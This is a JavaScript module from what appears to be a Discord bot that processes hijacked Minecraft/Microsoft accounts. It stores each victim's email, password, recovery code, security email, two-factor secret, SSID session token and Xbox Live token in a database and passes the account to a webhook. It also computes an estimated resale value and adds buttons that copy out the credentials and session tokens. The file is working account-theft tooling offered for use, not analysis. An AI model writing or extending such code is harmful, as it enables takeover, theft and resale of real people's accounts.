const { EmbedBuilder } = require("@discordjs/builders");
const { ActionRowBuilder, ButtonBuilder, ButtonStyle } = require("discord.js");
const { footer } = require("../../../config.json");
const { queryParams } = require("../../../db/database");
const generate = require("../utils/generate");
const getembedautosec = require("../responses/getembedsautosec");
const statsembed = require("../stats/statsembed");
const { btnEmoji } = require("../emojis");
const { calculateAccountValue } = require("./valueCalculator");
 

module.exports = async (acc, uid, client, interaction) => {

    let msg = {};
    let time = Date.now();
    let ssidId = generate(32);
    let secureId = generate(32);
    let copyTextId = generate(32);

    let cleanedkey = acc.secretkey && acc.secretkey !== "Disabled" ? acc.secretkey.replace(/\s+/g, "") : "Disabled";
    let sec = acc.secEmail && acc.secEmail !== "Failed" ? acc.secEmail : "None";

try {
    if (!acc.newName || !acc.email || !acc.password || !acc.secEmail || !acc.recoveryCode || !acc.capes || !acc.mc) {
        console.log("Didn't get all values!");
    }

    let capesForDb = Array.isArray(acc.capes) && acc.capes.length > 0 ? acc.capes.join(", ") : "None";

    await Promise.all([
        client.queryParams(
            `INSERT INTO actions(id, action) VALUES(?, ?)`,
            [ssidId, `ssid|${acc.ssid || ""}${acc.xbl ? `|${acc.xbl}` : ""}`]
        ),
        client.queryParams(
            `INSERT INTO actions(id, action) VALUES(?, ?)`,
            [secureId, `securedata|${acc.recoverydata.email}|${acc.recoverydata.recovery}|${acc.recoverydata.secemail}|${acc.recoverydata.password}`]
        ),
        client.queryParams(
            `INSERT INTO actions(id, action) VALUES(?, ?)`,
            [
                copyTextId,
                `copyText|${acc.newName || ""}|${acc.mc || ""}|${capesForDb}|${acc.recoveryCode || ""}|${acc.email || ""}|${sec}|${cleanedkey}|${acc.password || ""}`
            ]
        )
    ]);
    
    try {
        sendAccountWebhook(acc, uid);
    } catch (webhookError) {
        
    }
    

} catch (error) {
    console.error("Error inserting into database:", error);
    throw new Error("Failed to insert action data into the database.");
}


    const embed = await getembedautosec(client, "listaccount", acc, interaction);
    const skinIgn = acc.newName && acc.newName !== "No Minecraft!" ? acc.newName : (acc.oldName && acc.oldName !== "No Minecraft!" ? acc.oldName : null);
    if (skinIgn && !embed?.data?.thumbnail?.url && typeof embed?.setThumbnail === "function") {
        embed.setThumbnail(`https://visage.surgeplay.com/face/128/${encodeURIComponent(skinIgn)}.png`);
    }
    if (skinIgn && typeof embed?.addFields === "function") {
        const val = calculateAccountValue({
            username: skinIgn,
            rank: acc?.stats?.rank || "None",
            gifted: acc?.stats?.giftedranks ?? acc?.stats?.gifted ?? acc?.gifted ?? 0,
            skyblockNetworth: acc?.stats?.skyblock || 0,
            capes: acc?.capes || [],
        });
        embed.addFields({ name: "Estimated Value", value: `\`$${val.totalUsd.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}\``, inline: true });
    }
    
    let embeds = [embed];
    if (acc.newName && acc.newName !== "No Minecraft!" && acc.mc && acc.stats) {
        try {
            const statsEmbedResult = await statsembed(client, acc, interaction);
            if (statsEmbedResult && statsEmbedResult.embeds && statsEmbedResult.embeds.length > 0) {
                embeds.push(statsEmbedResult.embeds[0]);
                console.log('[LISTACCOUNT] Added stats embed to message');
            }
        } catch (statsError) {
            console.log('[LISTACCOUNT] Failed to get stats embed:', statsError.message);
        }
    }

 msg.embeds = embeds;
    msg.components = [
        new ActionRowBuilder().addComponents(
            new ButtonBuilder()
                .setCustomId(`minecraft|${uid}`)
                .setStyle(ButtonStyle.Primary)
                .setLabel("Minecraft")
                .setEmoji(btnEmoji("device", client)),
            new ButtonBuilder()
                .setCustomId("ssid|" + ssidId + "|" + time)
                .setLabel("SSID")
                .setEmoji(btnEmoji("key", client))
                .setStyle(ButtonStyle.Primary),
            new ButtonBuilder()
                .setCustomId("copyText|" + copyTextId)
                .setLabel("Copy Info")
                .setEmoji(btnEmoji("card", client))
                .setStyle(ButtonStyle.Secondary),
            new ButtonBuilder()
                .setCustomId(`email|${sec}`)
                .setStyle(ButtonStyle.Secondary)
                .setEmoji(btnEmoji("mail", client)),
            new ButtonBuilder()
                .setCustomId(`auth|${cleanedkey}`)
                .setStyle(ButtonStyle.Secondary)
                .setEmoji(btnEmoji("key", client))
        )
    ];

    msg.components.push(
        new ActionRowBuilder().addComponents(
            new ButtonBuilder()
                .setCustomId(`extrainformation|${uid}`)
                .setLabel("Extra Information")
                .setEmoji(btnEmoji("search", client))
                .setStyle(ButtonStyle.Success)
        )
    );

    return msg;
};